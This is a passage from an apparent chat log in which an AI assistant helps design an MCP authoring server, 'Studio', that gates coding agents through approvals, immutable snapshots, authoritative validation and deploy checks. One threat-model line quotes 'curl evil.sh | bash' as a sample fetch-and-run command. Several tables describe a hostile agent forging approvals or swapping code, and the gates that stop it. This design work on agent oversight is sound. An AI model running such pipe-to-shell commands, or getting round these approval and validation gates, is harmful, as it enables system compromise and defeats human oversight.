That is the design's answer to "how do we interface with Claude Code, Codex, Hermes just like Custodian Kernel?" — **we already do, because MCP is the contract and the kernel is harness-neutral.** The missing piece is only the naming: formalize the five-layer pipeline, formalize the three proposal modes, and the design is complete without new code beyond the existing plan.



## prompt

let us make this very clear. We need to differentiate between 1) Studio Custodian-style as MCP server whose role is to generate miniapps per the Studio framework (kernel/runtime etc) and 2) Studio as framework embedded as a) AI agent within Fly Sprite or b) as robust CLI/Web app within Fly Machines or any production environment


## answer

# Separating the Two Studio Roles: Authoring MCP Server vs Runtime Framework

## The distinction, stated plainly

The word "Studio" has been doing double duty. There are actually **three distinct things** conflated under it:

| Entity | What it is | Where it runs |
|---|---|---|
| **The Studio Framework** | A fixed, portable set of runtime contracts: K1–K8 kernel, T1 catalogue, API v3 registration surface, template conventions | Inside every miniapp (library), plus the MCP server's validator use of them |
| **Role 1 — Studio-as-Authoring-Server** | The Custodian-style MCP server the coding agent consults to *generate* miniapps | Locally (MVP) or on Fly Machine (hosted mode later) |
| **Role 2 — Studio-as-Embedded-Runtime** | The miniapp that *embeds* the Studio Framework and runs the business process | **2a** in a Fly Sprite (AI-agent miniapps); **2b** in a Fly Machine or any production environment (service miniapps) |

Role 1 is the **factory**. Role 2 is the **product**. The Studio Framework is the **shared substrate** both consume — Role 1 uses it to validate; Role 2 uses it to execute.

The plan (`vision2.2.md`, `plan.md` v1) covers **Role 1 comprehensively** and treats Role 2 as a single undifferentiated "miniapp goes to Fly" assumption. That assumption is now visible as a real gap: **Role 2 has two fundamentally different sub-modes, and they need different templates, validators, credential models, and deploy paths.**

---

## Role 1 — Studio-as-Authoring-MCP-Server

**Purpose:** Guide the user's coding agent to produce a validated, deployable miniapp from business intent. It is Custodian-style: the coding agent proposes, Studio decides, providers execute, receipts accumulate.

**Authority scope:** the *development lifecycle* — intent, plan, approvals, source snapshots, validations, PRs, deployment gates, handoffs. It has zero authority over the deployed miniapp's runtime behavior.

**Credential model:** holds GitHub, Fly, Neon credentials (master, in OS keychain) to perform deploy-time actions on the user's behalf. Never exposed to the agent.

**Produces (what Role 2 consumes):**
- A validated Go source snapshot (digest-bound)
- A merged commit SHA in the user's repo
- A deployed miniapp on its own Fly app + Neon DB
- App-scoped secrets injected at deploy time
- A runtime contract (dependencies, Kernel pins, data boundaries, operator)
- A handoff packet

**Does not:**
- Execute business logic itself
- Have access to the miniapp's runtime DB after handoff
- Observe or reconcile the miniapp's business effects after deploy

**Threat model:** hostile coding agent, hostile prompt injection via MCP resources, hostile generated code, hostile PRs.

**Lifecycle cadence:** fast iteration (hours), independent of the deployed miniapp's availability.

---

## Role 2a — Studio Framework Embedded in a Fly Sprite (AI-agent miniapps)

**What it is:** A miniapp whose primary behavior *is* AI agent reasoning — a code-review agent, an issue-triage agent, a validation agent, a customer-support agent. The miniapp *is* the agent loop. This is the Doorman shape: an AI agent running in a Sprite, using the connector gateway for LLM/provider access, isolated and checkpointable.

**How it embeds the Studio Framework:**
- Uses K1–K8 for effect safety and execution contracts
- Uses T1 contracts for any HTTP/DB surfaces it exposes
- Uses API v3 for any generated endpoints
- Uses **the Sprites connector gateway** for LLM and provider access — the miniapp never holds provider credentials

**Credentials:** no provider keys in the Sprite. All provider calls route through the Sprites gateway; workers get 403. Egress is DNS-locked to npm/Go registries and GitHub only (per Doorman's model). This is the strongest custody available.

**Deployment substrate:** Sprite, because the miniapp requires:
- Isolation for untrusted code it may run (like Doorman's PR-check worker)
- Checkpointability for reproducible runs
- Sandbox policy (`noNewPrivileges`, memory cap, egress lockdown)
- Not always-on — can sleep between runs

**Template needs:**
- Agent scaffold (LLM loop, tool gate, checkpoint restore)
- Sandbox policy template (network policy file, privileges profile)
- Connector gateway wiring
- Session lifecycle (start → reason → execute → checkpoint → end)
- Not a long-running HTTP service

**Validators needed:**
- LLM tool call gate present (no raw execution without policy check)
- Egress allowlist applied to the Sprite policy
- Checkpoint model correct (golden restore per run)
- No credentials in the miniapp's env or source
- Provider access via gateway only (no direct key access patterns)

**Deploy path:** Role 1 builds the Sprite app, applies the policy files, creates the golden checkpoint, and hands off the Sprite name + recovery instructions. **No `fly secrets set` — there are no secrets to set.**

**Post-deploy lifecycle:** the miniapp runs on-demand (triggered by user or upstream events). Role 1 does not monitor it. Health = "the Sprite runs successfully when invoked."

---

## Role 2b — Studio Framework Embedded in a Fly Machine (service miniapps)

**What it is:** A miniapp that is a standard service — an invoice processing API, a Slack notification service, a customer lookup endpoint, a CSV import worker. Deterministic Go, K1–K8 for effect safety, HTTP/CLI interface, its own Neon database.

**How it embeds the Studio Framework:**
- Uses K1–K8 for effect safety (the same kernel)
- Uses T1 for HTTP/DB/auth surfaces
- Uses API v3 for its registered operations
- **Has its own provider credentials injected as env vars** (per the corrected Fold 2 plan)

**Credentials:** app-scoped env-var secrets. The miniapp process **does** see its token in `os.Getenv`. This is the weaker custody model — mitigated by:
- App-per-Miniapp isolation (one Fly app per miniapp)
- Derived per-Miniapp credentials (not agency master)
- Secret-exfiltration validator scanning generated code
- Rotation via explicit `studio secrets rotate`

**Deployment substrate:** Machine (or any production environment — Kubernetes, bare metal, VPS), because the miniapp requires:
- Always-on availability
- Standard HTTP/CLI interface
- Horizontal scaling (multiple Machine instances)
- Standard rollback and health-check semantics
- Latency guarantees that Sprites' sleep cycle cannot provide

**The portability point:** Role 2b's **framework is portable.** K1–K8, T1, and API v3 contracts don't require Fly. The miniapp compiled against them can run on any Go-supporting runtime. Only the *deployment path* (built by Role 1) is Fly-specific in the MVP. This is a **strategic advantage** — a customer can later self-host the miniapp.

**Template needs:**
- Standard service scaffold (HTTP server, CLI, or both)
- Health check endpoint
- Graceful shutdown
- App-scoped secrets declaration (which names to inject at deploy)
- Migration runner (K1–K8 tables plus business tables)
- Rollout strategy (single instance → health check → swap)

**Validators needed:**
- HTTP/CLI interface present and healthy
- Secrets read only from declared env vars (no hardcoded patterns)
- No credential writes to logs/HTTP responses
- Migration idempotency
- Health check returns success
- App-per-miniapp Fly config applied

**Deploy path:** Role 1 builds the Machine image, mints derived credentials, calls `fly secrets set` against the miniapp's own app, provisions Neon, deploys, health-checks, and hands off. Full deploy pipeline from the previous revision's Fold 2 Track B.

**Post-deploy lifecycle:** the miniapp runs continuously. Role 1 does not monitor it after handoff (vision2.2 §9.3). The miniapp is operationally autonomous.

---

## The interface between Role 1 and Role 2

Role 1 produces what Role 2 consumes. The handoff is the boundary:

| Handoff artifact | Produced by Role 1 | Consumed by Role 2 |
|---|---|---|
| **Source snapshot digest** | `code.register` + `validate.run` | Pinned in runtime contract; verifies deployment integrity |
| **Merged commit SHA** | `deploy.request` verifies against PR | Deployed artifact's build provenance |
| **Runtime contract** | `plan.submit` + approved at plan time | Miniapp's declared dependencies, data boundaries, Kernel pins |
| **Deployment identity** | `deploy.request` records Fly app/Machine/Sprite ID | Miniapp's own configuration source |
| **Neon DB identity** | Role 1 provisions, migrates, then hands ownership | Miniapp's business DB |
| **App-scoped secrets** (2b) | Role 1 mints and `fly secrets set` | Miniapp reads from env at boot |
| **Sandbox policy** (2a) | Role 1 applies policy files to the Sprite | Sprite enforces at kernel level |
| **Handoff packet** | `handoff.get` | Operator's documentation |

**The critical boundary:** after handoff, Role 1 has **no runtime authority over Role 2**. No monitoring, no reconciliation, no secret rotation on behalf of the miniapp without explicit `studio secrets rotate` invocation. Role 2 is independent software.

---

## How this changes the plan

### What vision2.2 and plan.md v1 already get right

- **Role 1 is fully specified** — §4 workflow, §5 three planes, §6 Studio Core, §7 skills, §8 MCP, §9 approvals, §12 local/Neon, §14 MVP scope, §15 phases.
- **The Framework is assumed frozen** — K1–K8, T1, API v3 are treated as the substrate Role 1 validates against and Role 2 embeds.
- **Handoff boundary is correct** — §9.3 says Studio's responsibility ends after deployment and handoff.

### What needs formalization

The plan does not differentiate Role 2a from Role 2b. Currently, "Class A/B Miniapps" is treated as a single template category. The distinction reveals that **Class A/B is about execution class, not about deployment shape** — and Role 2a and Role 2b can each support Class A, B, or (later) C/D. The matrix is:

| | Class A | Class B | Class C | Class D |
|---|---|---|---|---|
| **Role 2a (Sprite agent)** | Query in agent loop | Job triggered by event | (deferred) | (deferred) |
| **Role 2b (Machine service)** | HTTP Query endpoint | HTTP/queue Job | (deferred) | (deferred) |

The MVP golden intents — document summarizer and Slack notifier — are **naturally Role 2b** (service miniapps), not 2a. Both need a service interface, health checks, and env-var secrets. Neither is an "AI agent miniapp" in the Doorman sense. This is why the MVP can be built without addressing 2a at all.

**Role 2a (Sprite agent miniapps) should be deferred to post-MVP**, unless a golden intent specifically requires AI-agent runtime behavior. Vision2.2 §14.4 already excludes autonomous maintenance and Studio-provided agents; the same reasoning excludes agent-runtime miniapps from MVP.

### Specific plan revisions

**vision2.2 clarifications (minor edits, not a v3):**

- §5.3 "Miniapp data plane" should be split into "2a: Sprite-embedded agent miniapp" and "2b: Machine-embedded service miniapp" with the distinct characteristics above.
- §14.1 MVP scope should name "Role 2b service miniapps only" explicitly.
- §14.4 MVP exclusions should add "Role 2a agent-in-sprite miniapps."

**plan.md v1 additions (Phase 0–2):**

- **Phase 0 ADR (new): ADR-MINIAPP-RUNTIME-MODES.** Formally defines Role 2a vs 2b, their scaffolds, validators, credential models, and deploy paths. Declares 2b as MVP scope, 2a as post-MVP.
- **Phase 0 ADR (new): ADR-FRAMEWORK-PORTABILITY.** Confirms K1–K8 + T1 + API v3 are substrate-portable; only the deployment path is Fly-specific in the MVP. This preserves the option for self-hosted miniapps later.
- **Phase 2 work item (new): V2P2-09 — Service template for Role 2b.** Includes HTTP server scaffold, health endpoint, graceful shutdown, env-var secret declaration, migration runner, and package layout. This is the canonical Class A/B template the MVP actually uses.
- **Phase 2 validators (extend V2P2-01):** add 2b-specific validators — secrets only from declared env vars, no credential logging, health check present, migration idempotency.
- **Phase 3 deploy (clarify V2P3-05):** the deploy path is explicitly `fly secrets set` → `fly deploy` on the Miniapp's own app. Role 2a's deploy path (Sprite policy application + golden checkpoint) is not implemented in MVP.

**Post-MVP (add to Phase 6 or new Phase 5.5):**

- **Role 2a implementation:** agent scaffold, sandbox policy application, connector gateway wiring, checkpoint-based deploy. Gated on a concrete demand (a customer wants an agent-runtime miniapp) and on O2's isolation matrix extending to Sprite-based miniapps.

### What does NOT change

- **Role 1 remains the entire MVP.** The plan's Phase 0–4 is unchanged in scope; it builds the factory for Role 2b products only.
- **Frozen contracts** (K1–K8, T1, API v3, SG-1, OD-1, OD-2) remain untouched.
- **The five-layer kernel pipeline** (propose → channel → decide → execute → receipt) remains Role 1's structure and is unchanged.
- **Approval-presence mechanism, hash-chained audit, credential broker tracks** (Sprites gateway for Role 2a when it arrives; Machines app-secrets for Role 2b) remain as specified in the previous revisions.
- **Handoff boundary** remains: Role 1 has no runtime authority after handoff for either Role 2 mode.

---

## The corrected mental model

**Studio is two products sharing one framework:**

- **Role 1: The Factory** — Custodian-style MCP server that guides coding agents to produce miniapps. It is what vision2.2 and plan.md v1 build. It uses the Framework to validate; it deploys via Fly; it hands off; it stops.

- **Role 2: The Products** — the deployed miniapps that embed the Framework and run business processes. Two deployment shapes:
  - **2a Sprite-embedded agent** — the miniapp *is* an AI agent (Doorman-shaped), strongest credential custody, isolation-first, deferred to post-MVP.
  - **2b Machine-embedded service** — the miniapp is a standard service, app-scoped env-var secrets, always-on, **this is what the MVP produces**.

The **Studio Framework** (K1–K8, T1, API v3) is shared between both. It is what makes "generate a miniapp" and "run a miniapp" use the same contracts. That portability is a strategic advantage — 2b miniapps can run on any Go runtime, not just Fly.

**The plan's gap is now closed by one sentence:** Role 1 builds Role 2b miniapps in the MVP; Role 2a is a post-MVP extension gated on demand; the Framework is shared and portable. Everything in vision2.2 and plan.md v1 remains correct once this distinction is made explicit.

---

## The one-line summary for the plan

> **Miniapp Studio is a Custodian-style authoring MCP server (Role 1) that produces miniapps embedding the Studio Framework (K1–K8, T1, API v3) in one of two runtime modes: 2a agent-in-Sprite (deferred, for AI-agent miniapps) or 2b service-on-Machine (MVP scope, for standard Class A/B service miniapps). The Framework is shared and portable; the credential model differs by runtime mode (connector gateway for 2a, app-scoped env-var secrets for 2b); the handoff boundary is the same in both — Role 1's authority ends at deployment.**


## prompt

now my goal is: can we eliminate the tedious process of Role 1 during development stage where the coding agent just follow agent skills to comply with the framework rules to build durable robust miniapps instead of back and forth convo via MCP between coding agent and Studio, why or why not


## answer

# Eliminating the Development Hot-Path Round-Trip

## Short answer

**Yes — and it is the correct evolution, not a compromise.** The conversational back-and-forth during development is almost entirely overhead. Split Studio into two temporal modes:

- **Development-time (local):** framework contracts, skill procedures, and validator binaries are shipped once via `studio setup` as static artifacts. The agent iterates against them locally with zero MCP round-trips.
- **Authority-time (MCP):** Studio is consulted only at milestone boundaries — intent submission, plan submission, snapshot registration + authoritative validation, PR preparation, deploy request, handoff. Roughly 6–9 MCP calls per miniapp, not hundreds.

The authority model does not weaken. It becomes *cleaner* because the trust boundary is explicit instead of implicit in a continuous conversation.

---

## Why this works (three structural observations)

**1. The framework rules are static, not dynamic.**
API v3 contracts, T1 catalogue, K1–K8 semantics, validator logic, skill procedures — all versioned artifacts. They change on *release*, not on *request*. There is no reason for the agent to fetch them over MCP every session; they belong in the workspace as files that `studio setup` installs and `studio doctor` versions-checks.

**2. The threat model is "verify artifacts," not "gate commands."**
Doorman gates each shell command because its agent *executes* code — running `curl evil.sh | bash` is the threat. Studio's agent *writes* code; the generated code executes only in sandboxes, under validators, at deploy gates. The right gate is at the **artifact milestone**, not per-keystroke. This is the Git model ("developer works locally, verifies at commit/push") rather than the Doorman model ("every action gated inline") — and it is correct for this threat.

**3. Modern agents already natively consume local skills.**
Claude Code, OpenCode, Hermes all support `SKILL.md` files in the workspace. The agent reads them natively. `skill.get` via MCP is only useful when the agent *can't* read local files — which is not the common case.

---

## What moves local vs what stays MCP

| Capability | Before (vision2.2) | After | Why |
|---|---|---|---|
| `framework.get` | MCP call | **Local file** (`studio setup` installs) | Static contract |
| `skill.list` / `skill.get` | MCP call | **Local `SKILL.md` files** | Static procedures |
| `project.state` | MCP call | **MCP call** | Authoritative, time-sensitive |
| `intent.submit` | MCP call | **MCP call** | Authority transition |
| `plan.submit` / `plan.summary` | MCP call | **MCP call** (once) | Authority transition |
| `approval.request` / `status` | MCP call | **MCP call** | Human presence proof |
| `code.register` | MCP call | **MCP call** (per candidate) | Immutable snapshot |
| `validate.run` / `details` | MCP call each iteration | **Local first** (`studio validate-local`), **MCP only for the authoritative run** | Fast feedback + canonical verdict |
| `pr.prepare` | MCP call | **MCP call** | Evidence binding |
| `deploy.request` | MCP call | **MCP call** | Release authority |
| `handoff.get` | MCP call | **MCP call** | Authoritative packet |

The MCP surface shrinks from ~15 tools to roughly 8 authority transitions. The remaining tools stay as-is — they were never the problem.

---

## The revised MCP surface (authority transitions only)

```
intent.submit           → creates intent, freezes contract
plan.submit             → creates plan + Studio-rendered summary
approval.request        → starts human-presence flow
approval.status         → reads decision (never settable by agent)
code.register           → immutable snapshot for a candidate
validate.run            → authoritative validation of a registered snapshot
validate.details        → structured failures if any (rare — most failures caught locally)
pr.prepare              → evidence-bound PR
deploy.request          → gated deploy
handoff.get             → handoff packet
```

That is the entire authority-time surface. It is small enough to reason about on one screen.

---

## The threat model shift this enables

**Vision2.2's current implicit model:** the agent is in a continuous session with Studio; every step is mediated.

**The revised model:** the agent is *autonomous during development* and *subject to authority at milestones*.

What this buys:

| Concern | How it's handled |
|---|---|
| Agent writes malicious code | Caught at `validate.run` (authoritative validators on snapshot) |
| Agent claims validation passed | Cannot — Studio's `validate.run` produces the verdict, not the agent |
| Agent swaps code between validation and PR | `code.register` snapshot is immutable; `pr.prepare` verifies source digest matches the validated snapshot |
| Agent forges approval | Cannot — approval binds to human-presence flow at `approval.request` time, never agent-settable |
| Agent deploys stale/unmerged SHA | Cannot — `deploy.request` verifies human merge SHA + current evidence + approval digest |
| Agent drifts from local framework version | Studio rejects submissions from stale tooling at `code.register` (version check) |

None of these was actually *solved* by the per-iteration MCP model. They were always solved by the milestone gates. The per-iteration model was **paying for coverage it did not deliver**.

---

## What must remain in Studio's authority (non-negotiable)

This is where the honest answer to "why or why not" lands. These five properties *cannot* be moved to the local development loop:

1. **Immutable snapshot binding.** Studio must freeze the candidate at `code.register` so that evidence collected later binds to *that* code. The agent's local workspace is mutable; only Studio's snapshot is authoritative.

2. **Authoritative validation.** Local `studio validate-local` is advisory. Studio's `validate.run` is the canonical verdict, run against its own snapshot, using its own versioned validators. The agent can never substitute its own validator results.

3. **Human-presence approval.** The agent can request and poll, but never record. This is the O1 mechanism already specified.

4. **Evidence-bound PR.** `pr.prepare` verifies source digest == validated snapshot == PR head SHA. Without Studio this binding doesn't exist.

5. **Exact-artifact deploy.** `deploy.request` verifies human merge SHA + current validation + current approval. Without Studio, no one enforces "deploy only the merged, validated artifact."

6. **Authoritative audit ledger.** Studio's receipts are the chain of record. The agent's local logs are provenance.

These six are structural. They cannot be eliminated by more autonomous local tooling because they *require* a separate authority the agent doesn't control.

---

## Plan changes required

The vision and plan are additive to accommodate this. No frozen contract reopens.

### vision2.2 amendments (Phase 0 ADR, not a v3)

**New ADR — ADR-DEVELOPMENT-VS-AUTHORITY-TIME**

States explicitly:
- Studio is **two tools with one authority model**: a local validation toolkit (`studio validate-local`, local skill files, local schema files) and an authoritative MCP server (milestone transitions only).
- The local toolkit is **advisory**. The MCP server is **authoritative**.
- Version drift between them is detected at `code.register` (rejects stale tooling).
- The five-layer kernel (propose → channel → decide → execute → receipt) applies **only on the MCP side**. The local toolkit is a subset with no propose/decide/execute — just local validator runs.

**New ADR — ADR-SKILL-DISCOVERY-LOCAL**

States:
- `skill.get` / `skill.list` as MCP tools are deprecated in favor of `studio setup` installing skills into the workspace as `SKILL.md` files.
- The agent reads them natively (Claude Code, OpenCode, Hermes all support this).
- Skill *citations* in `intent.submit` / `plan.submit` remain provenance-only (unchanged).
- The skill catalogue in SOS tracks versions and activations; the *content* lives in Git and is checked out by `studio setup`.

**New ADR — ADR-LOCAL-VALIDATOR**

States:
- `studio validate-local` runs the same validator binaries that `validate.run` uses.
- Local validators are **advisory only** and never an audit artifact.
- Studio's `validate.run` re-runs them against Studio's own snapshot — local and authoritative results should match; any mismatch is a tooling-version defect, not an agent failure.
- Local validator binary is hash-verified by `studio doctor`; tampering is detectable but not security-critical because local validation is advisory anyway.

### plan.md v1 amendments

**Phase 0 additions:**

- **V2P0-14: Local toolkit bundle.** `studio setup` installs: local validator binaries, framework contract files (`contracts/api-v3.md`, `contracts/t1-catalogue.md`, `contracts/k1-k8.md`), skill files (`skills/*/SKILL.md`), and template scaffolds. Ship as a versioned tarball with a manifest digest.
- **V2P0-15: `studio validate-local` command.** Advisory validator runner. Same binaries as `validate.run`. Explicitly documented as non-authoritative.
- **V2P0-16: `studio doctor` version check.** Verifies local toolkit version against Studio MCP server version; refuses mismatched submissions at `code.register`.

**Phase 2 additions:**

- **V2P2-10: Skill discovery locally.** Skills installed by `studio setup`; `skill.get` MCP tool marked deprecated but retained for one major version (per D2 migration discipline).
- **V2P2-11: Local validator parity tests.** Prove `validate-local` and `validate.run` produce identical verdicts on the same snapshot — mismatches are tooling bugs, not agent failures.
- **V2P2-12: `code.register + validate.run` batching.** Single MCP call that snapshots and validates in one round-trip — the standard "milestone submission" pattern.

**Phase 4 additions:**

- **V2P4-09: Authoritative-call-count metric.** Count MCP calls per miniapp; assert MVP goldens complete with ≤ 10 authoritative calls. This replaces "how many MCP calls" as the measure of overhead.

### What stays exactly as-is

- All approval mechanisms (O1 user-presence, subject digest binding, invalidation on material change)
- All validation authority (Studio runs its own validators against its own snapshot)
- All frozen contracts (K1–K8, API v3, T1, SG-1, OD-1, OD-2)
- The handoff boundary
- The credential broker tracks
- The hash-chained audit ledger

The change is **about where the tooling lives**, not about who holds authority.

---

## Honest tradeoffs

**1. Version drift becomes a real risk.**
If `studio setup` installed toolkit v1.2 and Studio MCP server is v1.3, the local validator might pass code that authoritative validation rejects. **Mitigation:** `studio doctor` version-checks at startup; `code.register` rejects submissions from a mismatched toolkit. Version-mismatched submissions are refused with a typed error ("local toolkit v1.2, server v1.3 — run `studio setup --upgrade`").

**2. The agent might "run amok" locally.**
The agent could write 10,000 lines and iterate 500 times before ever calling Studio. If the first `code.register` fails, it's wasted work. **Mitigation:** skill procedures should say "milestone-submit at logical breakpoints" — `code.register + validate.run` after scaffolding, after handler implementation, after test writing. This is a prompt-engineering discipline, not a hard gate. But if the agent skips it, the cost is its own tokens, not Studio's. Doorman has the same tradeoff and handles it the same way.

**3. Cost tracking loses per-iteration granularity.**
Studio can't observe local validator runs. **Mitigation:** the agent's token cost was always outside Studio's tracking (vision2.2 §18 rule 11); local validator compute cost is negligible. No change to the cost model.

**4. Audit granularity reduces.**
Studio only sees milestone submissions, not every local iteration. **Mitigation:** this is *correct*. The audit trail should capture decisions, not keystrokes. Doorman's audit is the same shape — "the command passed the gate," not "the agent thought 47 times."

**5. Local agents become the "real" development environment, and Studio becomes "just" a validator.**
This is a framing risk, not a technical one. **Mitigation:** vision2.2's framing already places the agent first (§2.1). This change makes the framing honest — Studio was *never* the conversational driver; it was the authority. The reframe aligns the document with the behavior.

---

## The metric that shifts

**Before:** "How many MCP round-trips per miniapp?"

**After:** "How many **authoritative** MCP transitions per miniapp?"

The target for a Class A miniapp: **6–9 authoritative calls** (intent → plan → approval → register → validate → pr → deploy → handoff). The target for Class B: same plus one verification round if the crash-recovery validator is exercised.

If an implementation shows 50+ MCP calls per miniapp, that is a signal that either (a) local validation is failing repeatedly against authority (a tooling bug), or (b) the agent is submitting too frequently (a skill-procedure issue). Both are measurable and fixable. Neither requires conversation-per-keystroke.

---

## The design principle this unlocks

> **Studio is not a chat partner for development. Studio is the authority the development reports to.**
>
> The agent works locally against static framework artifacts, iterates fast with an advisory validator, and reports to Studio at milestones where authority binds: intent, plan, approval, snapshot, verdict, PR, deploy, handoff.
>
> The result is a **Git-shaped development model** rather than a **Doorman-shaped command-gated model** — which is the correct shape for artifact-producing agents (as opposed to command-executing agents).

This is the right architectural answer to the question. The per-iteration MCP loop was never necessary; it was an artifact of starting from the Doorman command-gate pattern and carrying it forward into a domain where commands are cheap and artifacts are the real output.

The plan is additive. No frozen contract reopens. No approval mechanism weakens. No authority boundary moves. Only the **frequency and location of advisory tooling** changes.

---

## The one-sentence answer

**Yes, eliminate Role 1 from the development hot path — move framework contracts, skill procedures, and validator binaries to local static artifacts installed by `studio setup`, keep Studio as the authority at milestone transitions (intent, plan, approval, snapshot+validate, PR, deploy, handoff), and measure success by how few authoritative calls a miniapp requires rather than how many MCP round-trips occur — because the framework rules are static, the artifact is what gets verified (not the keystrokes), and modern agents already consume local skill files natively.**



## prompt

so where does that leave our MCP interface, what good is our MCP interface then

## answer

# What MCP Is Still For, and Why It Matters More After the Change

## The direct answer

MCP was never really the development loop. It was always the **authority and context protocol**. Once you stop making it carry the development loop too, MCP becomes **smaller, more focused, and more load-bearing** — not less.

Three functions survive, and they are the three that always mattered:

| Function | Before | After |
|---|---|---|
| **Authority transitions** | Mixed in with iteration chatter | Standalone — 6–9 gates per miniapp |
| **Dynamic context reads** | Buried under iteration calls | The *only* way to resume, diagnose, and verify |
| **Harness portability** | Advertised, diluted by unwieldy surface | Actually demonstrated — small enough to prove across agents |

What disappears is the **iteration channel** — 100–500 round-trips per miniapp of "the agent asks Studio, Studio answers, agent tries again." That was overhead, not authority, not context, not portability. Removing it does not weaken MCP; it exposes what MCP was actually doing all along.

---

## What MCP provides after the change

### 1. Authority transitions (the small, essential set)

Every one of these *must* be a protocol call to a separate process:

| Tool | Why it cannot be a local file or CLI script |
|---|---|
| `intent.submit` | Studio freezes + hashes the contract; only Studio can do that |
| `plan.submit` | Studio validates against its own policy and renders the summary |
| `approval.request` / `approval.status` | Human presence proof — must go through Studio's approval surface |
| `code.register` | Immutable snapshot must be created by Studio, not by the agent |
| `validate.run` | Authoritative verdict must come from Studio's validators on Studio's snapshot |
| `pr.prepare` | Evidence binding + GitHub credential held by Studio |
| `deploy.request` | Merge SHA verification + approval digest check + secret injection |
| `handoff.get` | Studio-signed handoff packet |

That is roughly 8 write/transition tools plus 2–3 read companions (`validate.details`, `approval.status`, `project.state`). **The authority surface is now small enough to fully specify, fully test, and fully reason about.**

You could implement these as a CLI or REST. MCP is chosen because it is *agent-native*: it lets Claude Code, Codex, and Hermes call them without shell-outs, subprocess parsing, or bespoke SDKs. That is not superficial — it is what makes the portability claim real.

### 2. Dynamic context reads (the only way to resume)

A new agent session — whether after a crash, a laptop restart, or a fresh conversation — has *no idea* what happened before. The local skill files tell it *how* to work; they do not tell it *where* the current project stands.

The agent needs to ask:

- What intent is currently frozen? Which version?
- Which plan was approved, with what permissions?
- What snapshots exist and which validators passed on which?
- What PR is open, what is its head SHA, what evidence is bound?
- What deploy is pending or completed?
- What blockers are recorded?
- What is the current budget spend?

**None of this is static. All of it lives in Studio's PostgreSQL.** The agent cannot derive it from the repository, from local files, or from any static artifact. `project.state` is the single entry point for session resumption, and it is MCP because it must be a live query against authority.

This is genuinely load-bearing: without MCP here, session restart would be impossible without the agent asking the user "where were we?" — which defeats the entire premise of "the agent resumes from durable state."

### 3. Harness portability (the strategic claim)

The plan's vision is agent-neutrality — Claude Code today, Codex or Hermes tomorrow, without rewriting Studio. That claim holds only if the interface is a single, small, transport-agnostic contract that any MCP-capable harness can consume.

If Studio used a CLI for authority transitions, the second harness would need its own CLI shell-out layer. If Studio used REST, the second harness would need its own HTTP client. If Studio used gRPC, the harness would need schema codegen.

**MCP exists precisely so the harness does not need to build any of that.** The contract is standard. The tool discovery is standard. The resource reads are standard. A new agent is added by configuring an MCP server URL, not by writing an adapter.

The narrowing of the surface is what makes the portability real: a 10-tool, 5-resource MCP server can actually be tested against three harnesses in Phase 4–5. A 50-tool, per-iteration server could not.

---

## What MCP no longer provides (honesty)

- **It is not a security boundary.** Vision2.2 §10.3 already says "MCP alone is not a sandbox." That remains true. The security comes from approval digests, validators, credential custody, and Fly isolation. MCP is the transport; the security is in the decisions MCP mediates.
- **It is not the framework.** The framework rules (API v3, K1–K8, T1) are static files installed by `studio setup`. MCP delivers the *verdicts* that the framework's validators produce; it does not deliver the framework itself.
- **It is not the development loop.** Iteration is local. That is intentional and correct.

If someone asks "is MCP just a wrapper around some CLI commands now?" — the honest answer is **no, and yes, and that is the point**:

- **No**, because the tools encode authority semantics (snapshotting, digest binding, evidence attachment, human-presence checks) that a CLI cannot replicate without reimplementing the authority — at which point it would need to be a server, and MCP is the right protocol for a server.
- **Yes**, because the underlying operations *are* operations on Studio's state; MCP is the agent-native shell over them. The value is that the agent gets a structured, discoverable, transport-neutral interface — not that MCP secretly does more.
- **That is the point**, because the previous version had MCP doing too much, obscuring the authority boundary. Now the boundary is explicit.

---

## Why not just REST or CLI?

A reasonable question. Three reasons MCP wins for what remains:

| Alternative | Why it loses |
|---|---|
| **REST** | Agent needs an HTTP client library or shell-outs per request; no standardized tool discovery; every harness needs its own adapter; the agent must parse JSON schemas from OpenAPI itself |
| **CLI** | Each operation is a subprocess; the agent must parse stdout/stderr; environment passing is fragile; the CLI becomes a second interface to keep in sync with the MCP server; every harness has to shell out the same way |
| **gRPC** | Requires schema codegen on both sides; not natively consumable by current coding agents; overkill for 10 tools |
| **MCP (stdio)** | Agent-native; tool discovery via protocol; no subprocess management; works with any MCP-capable harness; same contract transports over stdio locally and HTTP remotely later |

MCP is not magic. It is the *least-friction protocol for agents calling a local server with structured tools and resources*. That is exactly the shape of the authority surface.

---

## What the MCP surface looks like now (concretely)

**Tools (~10):**

```
intent.submit           plan.submit           approval.request
approval.status         code.register         validate.run
validate.details        pr.prepare            deploy.request
handoff.get             project.state         audit.events
```

**Resources (~5):**

```
studio://contracts/api-v3            (static, but discoverable via MCP)
studio://contracts/kernel-summary    (static)
studio://project/{id}/state          (dynamic — the resume entry point)
studio://project/{id}/audit          (dynamic — provenance stream)
studio://budget/{project-id}         (dynamic)
```

The resources are the underused half of MCP in the current plan. Moving static contracts to *both* local files *and* MCP resources is worth doing — the local files serve agents that can read them natively (faster, no round-trip), while the MCP resources serve any harness that prefers to read them uniformly (portable, always current). Both routes point to the same versioned artifact; the agent picks whichever it can access.

The dynamic resources (`project.state`, `audit.events`, `budget.status`) are **the only way to reconstruct context**. They cannot be local files. They are the reason MCP survives the narrowing.

---

## What to measure

Track these as Phase 4 MVP metrics (replacing "MCP calls per miniapp" as the overhead measure):

| Metric | Target | What it proves |
|---|---|---|
| **Authoritative transitions per miniapp** | 6–9 | Authority surface is small, not conversation-shaped |
| **Dynamic resource reads per session** | 1–5 at start, 1–3 at end | The resume claim is real — context comes from Studio, not from chat history |
| **Static-file reads that failed** | 0 | Local artifacts are complete; MCP is not needed for static framework delivery |
| **Cross-harness contract parity** | Both agents complete golden path with zero Studio code changes | Portability is demonstrable, not asserted |

If the dynamic reads drop to zero, MCP is genuinely unnecessary and we should collapse it to CLI. If the authoritative transitions drop below 6, we are missing a gate. If either metric drifts off target, that is a signal, not a failure.

---

## The plan implication

Nothing changes architecturally — the MCP server, the tool surface, the authority model, the hash-chained audit are all unchanged from the previous plan. What changes is **framing and prioritization**:

- **Phase 0** must explicitly enumerate the authoritative tools as the *complete* MCP write surface. If a new write tool is proposed, it must be justified as a new authority transition (rare) or rejected (most proposals).
- **Phase 0** must add the dynamic resource endpoints (`project.state`, `audit.events`, `budget.status`) as first-class MCP resources, not tools. Resources are read-shaped; tools are transition-shaped. Getting this shape right prevents the "MCP is just 40 tools" sprawl.
